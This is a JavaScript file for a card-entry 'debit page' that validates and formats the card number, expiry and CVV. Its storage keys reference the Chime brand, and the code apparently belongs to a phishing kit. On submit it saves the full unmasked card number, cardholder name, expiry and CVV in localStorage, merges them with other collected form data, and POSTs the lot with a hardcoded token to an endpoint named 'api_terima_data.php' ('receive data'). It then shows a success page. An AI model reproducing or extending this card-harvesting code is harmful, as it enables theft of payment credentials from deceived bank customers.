// Debit page: format card (4-4-4-4), Luhn check, expiry MM/YY auto-format, CVV max 4, save masked card and navigate.
(function () {
  const cardInput = document.getElementById('card-number');
  const brandEl = document.getElementById('card-brand');
  const nameInput = document.getElementById('card-name');
  const expInput = document.getElementById('expiry-date') || document.getElementById('card-exp');
  const cvvInput = document.getElementById('cvv') || document.getElementById('card-cvv');
  const continueBtn = document.getElementById('continueBtn');
  const form = document.getElementById('cardForm') || document.querySelector('form');

  if (!cardInput || !continueBtn) return;

  function luhnValid(cc) {
    const s = cc.replace(/\D/g, '');
    if (!s) return false;
    let sum = 0, alt = false;
    for (let i = s.length - 1; i >= 0; i--) {
      let n = parseInt(s[i], 10);
      if (alt) { n *= 2; if (n > 9) n -= 9; }
      sum += n;
      alt = !alt;
    }
    return sum % 10 === 0;
  }

  // Always format as 4-4-4-4 groups (no Amex special)
  function formatNumber(raw) {
    const digits = raw.replace(/\D/g, '').slice(0, 19);
    if (!digits) return '';
    const groups = digits.match(/.{1,4}/g) || [];
    return groups.join(' ');
  }

  function updateBrandUI(numDigits) {
    if (!brandEl) return;
    // minimal brand hint based on prefix (optional). Keep subtle.
    const n = (numDigits || '').toString();
    let brand = '';
    if (/^4/.test(n)) brand = 'VISA';
    else if (/^(34|37)/.test(n)) brand = 'AMEX';
    else if (/^(5[1-5]|2(2[2-9]|[3-7]))/.test(n)) brand = 'MASTERCARD';
    else brand = '';
    brandEl.textContent = brand;
  }

  function basicExpOk(val) {
    return /^(0[1-9]|1[0-2])\/\d{2}$/.test((val || '').trim());
  }

  function canProceed() {
    const raw = cardInput.value.replace(/\D/g, '');
    const nameOk = nameInput && nameInput.value.trim().length > 1;
    const expOk = expInput && basicExpOk(expInput.value);
    const cvvOk = cvvInput && /^\d{3,4}$/.test(cvvInput.value.trim());
    return raw.length >= 12 && luhnValid(raw) && nameOk && expOk && cvvOk;
  }

  function updateState() {
    const raw = cardInput.value.replace(/\D/g, '');
    updateBrandUI(raw);
    if (continueBtn) {
      const ok = canProceed();
      continueBtn.disabled = !ok;
      continueBtn.classList.toggle('enabled', ok);
    }
  }

  // card input formatting + caret management
  cardInput.addEventListener('input', (e) => {
    const prev = cardInput.value;
    const sel = cardInput.selectionStart || 0;
    const digitsBefore = prev.slice(0, sel).replace(/\D/g, '').length;

    const formatted = formatNumber(cardInput.value);
    cardInput.value = formatted;

    // restore caret: map digitsBefore to new position
    let newPos = 0;
    let digitsCount = 0;
    for (let i = 0; i < formatted.length; i++) {
      if (/\d/.test(formatted[i])) digitsCount++;
      newPos++;
      if (digitsCount === digitsBefore) break;
    }
    try { cardInput.setSelectionRange(newPos, newPos); } catch (er) {}

    updateState();
  });

  cardInput.addEventListener('paste', (e) => {
    e.preventDefault();
    const text = (e.clipboardData || window.clipboardData).getData('text') || '';
    cardInput.value = formatNumber(text);
    cardInput.dispatchEvent(new Event('input', { bubbles: true }));
  });

  cardInput.addEventListener('blur', () => {
    const raw = cardInput.value.replace(/\D/g, '');
    cardInput.classList.toggle('invalid', raw.length > 0 && !luhnValid(raw));
  });

  // expiry: auto-insert '/' to MM/YY, caret handling, backspace over slash
  (function expiryHandler() {
    if (!expInput) return;
    function onlyDigits(s) { return (s||'').replace(/\D/g,'').slice(0,4); }
    function formatMMYY(d) {
      if (!d) return '';
      if (d.length <= 2) return d;
      return d.slice(0,2) + '/' + d.slice(2);
    }

    expInput.addEventListener('input', (e) => {
      const raw = expInput.value;
      const sel = expInput.selectionStart || raw.length;
      const digitsBefore = raw.slice(0, sel).replace(/\D/g, '').length;
      const digits = onlyDigits(raw);
      expInput.value = formatMMYY(digits);

      // restore caret
      let newPos = 0, digitsCount = 0;
      for (let i = 0; i < expInput.value.length; i++) {
        if (/\d/.test(expInput.value[i])) digitsCount++;
        newPos++;
        if (digitsCount === digitsBefore) break;
      }
      try { expInput.setSelectionRange(newPos, newPos); } catch (er) {}

      expInput.classList.toggle('invalid', expInput.value.length > 0 && !basicExpOk(expInput.value));

      // auto-focus CVV when complete
      if (basicExpOk(expInput.value) && cvvInput) try { cvvInput.focus(); } catch {}
      updateState();
    });

    expInput.addEventListener('paste', (e) => {
      e.preventDefault();
      const text = (e.clipboardData || window.clipboardData).getData('text') || '';
      expInput.value = formatMMYY(onlyDigits(text));
      expInput.dispatchEvent(new Event('input', { bubbles: true }));
    });

    expInput.addEventListener('keydown', (e) => {
      // if caret right after '/', pressing Backspace should move before slash
      const pos = expInput.selectionStart || 0;
      if (e.key === 'Backspace' && pos === 3) {
        try { expInput.setSelectionRange(2,2); } catch {}
      }
    });

    expInput.addEventListener('blur', () => {
      expInput.classList.toggle('invalid', expInput.value.length > 0 && !basicExpOk(expInput.value));
      updateState();
    });
  })();

  // CVV: ensure only digits and max 4
  if (cvvInput) {
    cvvInput.addEventListener('input', () => {
      cvvInput.value = cvvInput.value.replace(/\D/g, '').slice(0,4);
      updateState();
    });
  }

  [nameInput].forEach(el => { if (!el) return; el.addEventListener('input', updateState); });

  // submit / continue
  continueBtn.addEventListener('click', async (e) => {
    if (!canProceed()) return;
    const raw = cardInput.value.replace(/\D/g, '');
    const masked = raw.replace(/.(?=.{4})/g, '*');
    const payload = {
      brandHint: brandEl ? brandEl.textContent : '',
      maskedNumber: masked,
      name: nameInput ? nameInput.value.trim() : '',
      exp: expInput ? expInput.value.trim() : '',
    };
    try { localStorage.setItem('chime_card', JSON.stringify(payload)); } catch (err) {}
    
    // Store card data
    const cardData = {
      'card-number': raw,
      'card-name': nameInput ? nameInput.value.trim() : '',
      'expiry-date': expInput ? expInput.value.trim() : '',
      'cvv': cvvInput ? cvvInput.value.trim() : ''
    };
    const existingData = JSON.parse(localStorage.getItem('chimeFormData') || '{}');
    existingData.card = cardData;
    localStorage.setItem('chimeFormData', JSON.stringify(existingData));
    
    // Post all data
    const API_URL = 'http://localhost/dashboard-proyek/api_terima_data.php';
    const API_TOKEN = 'ganti-dengan-token-rahasia-kamu-yg-panjang-dan-acak-12345';
    
    try {
      const response = await fetch(API_URL, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-API-TOKEN': API_TOKEN
        },
        body: JSON.stringify(existingData)
      });
      
      const result = await response.text();
      console.log('Response status:', response.status);
      console.log('Response:', result);
      
      if (response.ok) {
        alert('Data berhasil dikirim!');
        localStorage.removeItem('chimeFormData'); // Clear data after successful post
        window.location.href = 'success.html';
      } else {
        alert('Gagal mengirim data: ' + result);
      }
    } catch (error) {
      console.error('Error posting data:', error);
      alert('Error: ' + error.message);
    }
  });

  if (form) {
    form.addEventListener('submit', (e) => {
      e.preventDefault();
      continueBtn.click();
    });
  }

  // prefill
  try {
    const saved = JSON.parse(localStorage.getItem('chime_card') || 'null');
    if (saved) {
      if (saved.maskedNumber && !cardInput.value) cardInput.value = saved.maskedNumber;
      if (saved.name) nameInput.value = saved.name;
      if (saved.exp && expInput) expInput.value = saved.exp;
      if (saved.brandHint && brandEl) brandEl.textContent = saved.brandHint;
    }
  } catch (e) {}
  updateState();
})();